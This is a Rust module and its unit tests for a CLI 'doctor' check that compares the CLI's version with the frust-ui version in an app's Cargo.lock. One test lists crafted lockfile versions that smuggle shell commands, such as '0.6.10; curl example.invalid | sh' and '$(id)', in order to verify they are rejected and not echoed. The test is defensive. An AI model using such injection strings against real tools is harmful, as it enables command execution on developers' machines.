//! Whether the `frust` CLI and the Frust crates an app resolves are the same
//! release. A difference is worth a warning, never an error: the CLI's version
//! drives templates and project wiring, while the app's lockfile decides what
//! is compiled.
//!
//! The app's version is the `frust-ui` entry of the `Cargo.lock` cargo would
//! use: the one at the app's workspace root, which is the app's own directory
//! for a standalone app. Versions are compared as exact strings. A manifest
//! requirement is never compared, only quoted: it says what cargo may pick,
//! not what it picked.
//!
//! Reads a few small files, runs no process and never fails: whatever cannot
//! be read or told apart is [`FrustVersion::Unknown`].

use std::fs;
use std::path::{Path, PathBuf};

use serde::Deserialize;
use toml_edit::{DocumentMut, Item, TableLike};

use crate::cargo_manifest::read_app_manifest;
use crate::facade_key::facade_entries;

/// The published name of the facade crate.
const FACADE_PACKAGE: &str = "frust-ui";

/// How the app's `frust-ui` version relates to the CLI's.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum FrustVersion {
    /// The app resolves the CLI's own version.
    Same,
    /// The app resolves another version.
    Differs { cli: String, app: String },
    /// No registry version could be told; `reason` says why.
    Unknown { reason: String },
}

impl FrustVersion {
    /// The warning for a difference, without any status marker; `None` when
    /// there is nothing to warn about.
    pub fn warning(&self) -> Option<String> {
        let Self::Differs { cli, app } = self else {
            return None;
        };
        let (cli_series, app_series) = (series(cli), series(app));
        Some(if cli_series == app_series {
            format!(
                "frust CLI {cli} and this app's frust-ui {app} differ. The CLI builds apps on \
                 other {cli_series}.x versions, but templates and project wiring follow the CLI's \
                 version; install the matching CLI with `cargo install frust-cli --version {app}` \
                 if a build step fails."
            )
        } else {
            format!(
                "frust CLI {cli} and this app's frust-ui {app} differ: the CLI and the app's \
                 crates are from different release series ({cli_series} and {app_series}), so the \
                 CLI's templates and project wiring may not fit the app. Install the matching CLI \
                 with `cargo install frust-cli --version {app}`."
            )
        })
    }

    /// The `frust doctor` row, for a CLI at `cli_version`.
    pub fn line(&self, cli_version: &str) -> String {
        match self {
            Self::Same => {
                format!("[\u{2713}] Frust version: CLI and app's frust-ui are both {cli_version}")
            }
            Self::Differs { .. } => format!("[!] {}", self.warning().unwrap_or_default()),
            Self::Unknown { reason } => format!("[i] Frust version not compared: {reason}"),
        }
    }
}

/// The `major.minor` part of a version: before 1.0 another minor is a
/// breaking release, so this is what two versions must share to be close.
fn series(version: &str) -> &str {
    match version.match_indices('.').nth(1) {
        Some((end, _)) => &version[..end],
        None => version,
    }
}

/// Whether `version` is `MAJOR.MINOR.PATCH` with an optional pre-release or
/// build suffix of `[0-9A-Za-z.+-]`. The app's lockfile is input, and its
/// version is printed into a command a developer may paste.
fn is_semantic_version(version: &str) -> bool {
    let suffix_start = version.find(['-', '+']).unwrap_or(version.len());
    let (core, suffix) = version.split_at(suffix_start);
    let numbers: Vec<&str> = core.split('.').collect();
    let core_ok = numbers.len() == 3
        && numbers
            .iter()
            .all(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()));
    let suffix_ok = suffix.is_empty()
        || (suffix.len() > 1
            && suffix
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'+' | b'-')));
    core_ok && suffix_ok
}

/// Compares `cli_version` with the `frust-ui` version the app at
/// `project_root` resolves.
pub fn check_frust_version(project_root: &Path, cli_version: &str) -> FrustVersion {
    match app_version(project_root) {
        Ok(app) if app == cli_version => FrustVersion::Same,
        Ok(app) => FrustVersion::Differs {
            cli: cli_version.to_string(),
            app,
        },
        Err(reason) => FrustVersion::Unknown { reason },
    }
}

#[derive(Deserialize)]
struct Lock {
    #[serde(default, rename = "package")]
    packages: Vec<LockPackage>,
}

#[derive(Deserialize)]
struct LockPackage {
    name: String,
    version: String,
    source: Option<String>,
    #[serde(default)]
    dependencies: Vec<String>,
}

/// The registry version of `frust-ui` the app resolves, or why none can be
/// told.
fn app_version(project_root: &Path) -> Result<String, String> {
    let manifest = read_app_manifest(project_root)
        .ok_or_else(|| "the app's Cargo.toml is missing or unreadable".to_string())?;
    let (root, root_manifest) = workspace_root(project_root, &manifest);
    let lock_path = root.join("Cargo.lock");
    let text = match fs::read_to_string(&lock_path) {
        Ok(text) => text,
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => {
            return Err(requirement_reason(&manifest, &root_manifest));
        }
        Err(err) => return Err(format!("could not read {}: {err}", lock_path.display())),
    };
    let lock: Lock =
        toml::from_str(&text).map_err(|_| format!("{} is malformed", lock_path.display()))?;
    let entries: Vec<&LockPackage> = lock
        .packages
        .iter()
        .filter(|package| package.name == FACADE_PACKAGE)
        .collect();
    let entry = match entries.as_slice() {
        [] => return Err(requirement_reason(&manifest, &root_manifest)),
        [only] => *only,
        several => the_apps_entry(&lock, &manifest, several).ok_or_else(|| {
            let versions: Vec<&str> = several.iter().map(|p| p.version.as_str()).collect();
            format!(
                "Cargo.lock holds several frust-ui packages ({}) and which one this app uses \
                 cannot be told",
                versions.join(", ")
            )
        })?,
    };
    if !is_semantic_version(&entry.version) {
        return Err(format!(
            "the frust-ui version in {} is not a semantic version",
            lock_path.display()
        ));
    }
    let from_registry = entry
        .source
        .as_deref()
        .is_some_and(|s| s.starts_with("registry+") || s.starts_with("sparse+"));
    if !from_registry {
        return Err(format!(
            "the app's frust-ui {} is a path or git dependency, not a registry release",
            entry.version
        ));
    }
    Ok(entry.version.clone())
}

/// Which of `candidates` the app's own lock entry depends on. cargo spells a
/// dependency `name version` (plus ` (source)` when needed) exactly when the
/// name alone would be ambiguous.
fn the_apps_entry<'a>(
    lock: &Lock,
    manifest: &DocumentMut,
    candidates: &[&'a LockPackage],
) -> Option<&'a LockPackage> {
    let name = manifest.get("package")?.get("name")?.as_str()?;
    let app = lock
        .packages
        .iter()
        .find(|package| package.name == name && package.source.is_none())?;
    let mut matches = candidates.iter().copied().filter(|candidate| {
        app.dependencies.iter().any(|dependency| {
            let mut parts = dependency.split_whitespace();
            parts.next() == Some(FACADE_PACKAGE)
                && parts.next() == Some(candidate.version.as_str())
                && parts.next().is_none_or(|source| {
                    let source = source.trim_start_matches('(').trim_end_matches(')');
                    candidate.source.as_deref() == Some(source)
                })
        })
    });
    let first = matches.next()?;
    matches.next().is_none().then_some(first)
}

/// The directory whose `Cargo.lock` cargo uses for the app, with that
/// directory's manifest: the app itself when it declares `[workspace]`, else
/// the one `package.workspace` names, else the nearest ancestor declaring a
/// workspace that does not exclude the app, else the app again. As in cargo, a
/// path under a `members` entry is not excluded.
fn workspace_root(project_root: &Path, manifest: &DocumentMut) -> (PathBuf, DocumentMut) {
    let own = || (project_root.to_path_buf(), manifest.clone());
    if manifest.contains_key("workspace") {
        return own();
    }
    if let Some(named) = manifest
        .get("package")
        .and_then(|package| package.get("workspace"))
        .and_then(Item::as_str)
    {
        let root = project_root.join(named);
        return match read_app_manifest(&root) {
            Some(document) => (root, document),
            None => own(),
        };
    }
    for ancestor in project_root.ancestors().skip(1) {
        let Some(document) = read_app_manifest(ancestor) else {
            continue;
        };
        let Some(workspace) = document.get("workspace") else {
            continue;
        };
        let covers = |key: &str| {
            workspace
                .get(key)
                .and_then(Item::as_array)
                .is_some_and(|paths| {
                    paths
                        .iter()
                        .filter_map(|path| path.as_str())
                        .any(|path| project_root.starts_with(ancestor.join(path)))
                })
        };
        if covers("members") || !covers("exclude") {
            return (ancestor.to_path_buf(), document);
        }
    }
    own()
}

/// Why no version is known when the lockfile has nothing to say, quoting what
/// the manifest asks for.
fn requirement_reason(manifest: &DocumentMut, root_manifest: &DocumentMut) -> String {
    let Some(dependency) = facade_dependency(manifest, root_manifest) else {
        return "the app's Cargo.toml names no frust-ui dependency".to_string();
    };
    let table = dependency.as_table_like();
    if table.is_some_and(|t| t.contains_key("path") || t.contains_key("git")) {
        return "the app's frust-ui is a path or git dependency".to_string();
    }
    let requirement = dependency
        .as_str()
        .or_else(|| table?.get("version")?.as_str());
    match requirement {
        Some(requirement) => format!(
            "Cargo.lock has no frust-ui entry; Cargo.toml requires `{requirement}`, which is a \
             requirement, not a resolved version"
        ),
        None => "Cargo.lock has no frust-ui entry and Cargo.toml names no version".to_string(),
    }
}

/// The first facade entry of the app's dependency tables, under whatever key;
/// a `workspace = true` entry answers with the workspace's own.
fn facade_dependency<'a>(
    manifest: &'a DocumentMut,
    root_manifest: &'a DocumentMut,
) -> Option<&'a Item> {
    let inherited: Option<&dyn TableLike> = root_manifest
        .get("workspace")
        .and_then(|workspace| workspace.get("dependencies"))
        .and_then(Item::as_table_like);
    let targets = manifest
        .get("target")
        .and_then(Item::as_table_like)
        .into_iter()
        .flat_map(|targets| targets.iter())
        .filter_map(|(_, target)| target.as_table_like()?.get("dependencies"));
    let tables: Vec<&dyn TableLike> = manifest
        .get("dependencies")
        .into_iter()
        .chain(targets)
        .filter_map(Item::as_table_like)
        .collect();
    for table in tables {
        for (key, item) in table.iter() {
            let is_inherited = item
                .as_table_like()
                .and_then(|t| t.get("workspace"))
                .and_then(Item::as_bool)
                == Some(true);
            if is_inherited {
                let shared =
                    inherited.and_then(|deps| facade_entries(deps).find(|(name, _)| *name == key));
                if let Some((_, item)) = shared {
                    return Some(item);
                }
            }
        }
        if let Some((_, item)) = facade_entries(table).next() {
            return Some(item);
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::{AtomicU32, Ordering};

    const CLI: &str = "0.6.11";
    const REGISTRY: &str = "registry+https://github.com/rust-lang/crates.io-index";
    const APP: &str = "[package]\nname = \"app\"\nversion = \"0.1.0\"\n\n[dependencies]\n\
                       frust = { package = \"frust-ui\", version = \"=0.6.10\" }\n";

    fn temp_dir(tag: &str) -> PathBuf {
        static COUNTER: AtomicU32 = AtomicU32::new(0);
        let n = COUNTER.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!(
            "frust-drive-frust-version-{tag}-{}-{n}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn project(tag: &str, manifest: &str, lock: Option<&str>) -> PathBuf {
        let dir = temp_dir(tag);
        fs::write(dir.join("Cargo.toml"), manifest).unwrap();
        if let Some(lock) = lock {
            fs::write(dir.join("Cargo.lock"), lock).unwrap();
        }
        dir
    }

    fn package(name: &str, version: &str, source: Option<&str>, deps: &[&str]) -> String {
        let mut text = format!("[[package]]\nname = \"{name}\"\nversion = \"{version}\"\n");
        if let Some(source) = source {
            text.push_str(&format!("source = \"{source}\"\n"));
        }
        if !deps.is_empty() {
            let deps: Vec<String> = deps.iter().map(|d| format!("\"{d}\"")).collect();
            text.push_str(&format!("dependencies = [{}]\n", deps.join(", ")));
        }
        text.push('\n');
        text
    }

    fn lock(packages: &[String]) -> String {
        format!("version = 4\n\n{}", packages.concat())
    }

    fn facade(version: &str) -> String {
        package(FACADE_PACKAGE, version, Some(REGISTRY), &[])
    }

    fn check(tag: &str, manifest: &str, lock: Option<&str>) -> FrustVersion {
        let dir = project(tag, manifest, lock);
        let out = check_frust_version(&dir, CLI);
        let _ = fs::remove_dir_all(&dir);
        out
    }

    fn reason(found: FrustVersion) -> String {
        match found {
            FrustVersion::Unknown { reason } => reason,
            other => panic!("expected Unknown, got {other:?}"),
        }
    }

    fn differs(app: &str) -> FrustVersion {
        FrustVersion::Differs {
            cli: CLI.to_string(),
            app: app.to_string(),
        }
    }

    /// The manifest keys the facade `frust` (package renamed), so this also
    /// covers finding it by package name.
    #[test]
    fn a_locked_version_equal_to_the_clis_is_same() {
        let lock = lock(&[facade(CLI)]);
        assert_eq!(check("same", APP, Some(&lock)), FrustVersion::Same);
    }

    #[test]
    fn a_locked_version_other_than_the_clis_reports_both() {
        let lock = lock(&[facade("0.6.10")]);
        assert_eq!(check("differs", APP, Some(&lock)), differs("0.6.10"));
    }

    #[test]
    fn of_two_locked_versions_the_one_the_app_depends_on_is_reported() {
        let lock = lock(&[
            package("app", "0.1.0", None, &["frust-ui 0.6.10", "other"]),
            facade(CLI),
            facade("0.6.10"),
        ]);
        assert_eq!(check("two", APP, Some(&lock)), differs("0.6.10"));
    }

    #[test]
    fn two_locked_versions_with_no_app_entry_are_unknown() {
        let lock = lock(&[facade(CLI), facade("0.6.10")]);
        let reason = reason(check("two-untold", APP, Some(&lock)));
        assert!(reason.contains("several frust-ui"), "{reason}");
    }

    #[test]
    fn no_lock_file_quotes_the_requirement_and_compares_nothing() {
        for requirement in ["=0.6.10", "=0.6.11"] {
            let manifest = APP.replace("=0.6.10", requirement);
            let reason = reason(check("no-lock", &manifest, None));
            assert!(reason.contains(&format!("`{requirement}`")), "{reason}");
        }
        let plain = "[dependencies]\nfrust-ui = \"0.6\"\n";
        let reason = reason(check("no-lock-plain", plain, None));
        assert!(reason.contains("`0.6`"), "{reason}");
    }

    #[test]
    fn a_path_or_git_dependency_is_unknown() {
        let manifest = "[package]\nname = \"app\"\n\n[dependencies]\n\
                        frust = { package = \"frust-ui\", path = \"../frust\" }\n";
        let without_lock = reason(check("path-no-lock", manifest, None));
        assert!(without_lock.contains("path or git"), "{without_lock}");
        for source in [None, Some("git+https://example.invalid/frust#abc")] {
            let lock = lock(&[package(FACADE_PACKAGE, CLI, source, &[])]);
            let locked = reason(check("path-lock", manifest, Some(&lock)));
            assert!(locked.contains("path or git"), "{locked}");
        }
    }

    #[test]
    fn a_malformed_lock_file_is_unknown() {
        for text in ["[[package", "[[package]]\nname = 3\n"] {
            let reason = reason(check("malformed", APP, Some(text)));
            assert!(reason.contains("malformed"), "{reason}");
        }
    }

    #[test]
    fn a_missing_or_malformed_manifest_is_unknown() {
        let dir = temp_dir("no-manifest");
        reason(check_frust_version(&dir, CLI));
        fs::write(dir.join("Cargo.toml"), "[dependencies").unwrap();
        reason(check_frust_version(&dir, CLI));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_app_without_the_facade_is_unknown() {
        let lock = lock(&[package("app", "0.1.0", None, &[])]);
        let reason = reason(check("none", "[package]\nname = \"app\"\n", Some(&lock)));
        assert!(reason.contains("no frust-ui dependency"), "{reason}");
    }

    #[test]
    fn a_workspace_member_reads_the_roots_lock_and_inherited_requirement() {
        let root = temp_dir("workspace");
        fs::write(
            root.join("Cargo.toml"),
            "[workspace]\nmembers = [\"app\"]\n\n[workspace.dependencies]\n\
             ui = { package = \"frust-ui\", version = \"=0.6.9\" }\n",
        )
        .unwrap();
        let app = root.join("app");
        fs::create_dir_all(&app).unwrap();
        fs::write(
            app.join("Cargo.toml"),
            "[package]\nname = \"app\"\n\n[dependencies]\nui.workspace = true\n",
        )
        .unwrap();
        let requirement = reason(check_frust_version(&app, CLI));
        assert!(requirement.contains("`=0.6.9`"), "{requirement}");
        fs::write(root.join("Cargo.lock"), lock(&[facade("0.6.9")])).unwrap();
        assert_eq!(check_frust_version(&app, CLI), differs("0.6.9"));
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn a_difference_within_one_minor_series_is_reassuring() {
        let warning = differs("0.6.3").warning().unwrap();
        assert!(warning.contains("other 0.6.x versions"), "{warning}");
        assert!(!warning.contains("different release series"), "{warning}");
    }

    #[test]
    fn another_minor_or_major_series_is_a_stronger_warning() {
        for app in ["0.7.0", "0.5.3", "1.6.11", "0.60.0"] {
            let warning = differs(app).warning().unwrap();
            assert!(warning.contains("different release series"), "{warning}");
            assert!(!warning.contains("builds apps on"), "{warning}");
            assert!(
                warning.contains(&format!("`cargo install frust-cli --version {app}`")),
                "{warning}"
            );
        }
    }

    #[test]
    fn a_lock_version_that_is_not_a_semantic_version_is_unknown_and_not_echoed() {
        for crafted in [
            "0.6.10; curl example.invalid | sh",
            "0.6.10 && true",
            "$(id)",
            "0.6.10`id`",
            "0.6.10-$(id)",
            "0.6.10+",
            "0.6",
            "0.6.10.1",
            "",
        ] {
            let lock = lock(&[facade(crafted)]);
            let found = check("crafted", APP, Some(&lock));
            assert_eq!(found.warning(), None, "{crafted:?}");
            let reason = reason(found);
            assert!(reason.contains("not a semantic version"), "{reason}");
            if !crafted.is_empty() {
                assert!(!reason.contains(crafted), "{reason}");
            }
        }
    }

    #[test]
    fn a_pre_release_or_build_suffix_is_accepted() {
        for app in ["0.7.0-rc.1", "0.6.11+build-5", "0.6.11-alpha.1+001"] {
            let lock = lock(&[facade(app)]);
            assert_eq!(check("suffix", APP, Some(&lock)), differs(app));
        }
    }

    /// cargo includes a path listed in `members` even when `exclude` also
    /// covers it; one only excluded stays on its own.
    #[test]
    fn a_member_listed_and_excluded_reads_the_roots_lock() {
        let root = temp_dir("member-and-excluded");
        fs::write(
            root.join("Cargo.toml"),
            "[workspace]\nmembers = [\"apps/one\"]\nexclude = [\"apps\"]\n",
        )
        .unwrap();
        fs::write(root.join("Cargo.lock"), lock(&[facade("0.6.9")])).unwrap();
        for name in ["one", "two"] {
            let app = root.join("apps").join(name);
            fs::create_dir_all(&app).unwrap();
            fs::write(app.join("Cargo.toml"), APP).unwrap();
        }
        assert_eq!(
            check_frust_version(&root.join("apps/one"), CLI),
            differs("0.6.9")
        );
        reason(check_frust_version(&root.join("apps/two"), CLI));
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn the_three_renderings() {
        assert_eq!(
            FrustVersion::Same.line(CLI),
            "[\u{2713}] Frust version: CLI and app's frust-ui are both 0.6.11"
        );
        assert_eq!(FrustVersion::Same.warning(), None);
        assert_eq!(
            differs("0.6.10").line(CLI),
            "[!] frust CLI 0.6.11 and this app's frust-ui 0.6.10 differ. The CLI builds apps on \
             other 0.6.x versions, but templates and project wiring follow the CLI's version; \
             install the matching CLI with `cargo install frust-cli --version 0.6.10` if a build \
             step fails."
        );
        let unknown = FrustVersion::Unknown {
            reason: "why".to_string(),
        };
        assert_eq!(unknown.line(CLI), "[i] Frust version not compared: why");
        assert_eq!(unknown.warning(), None);
    }
}
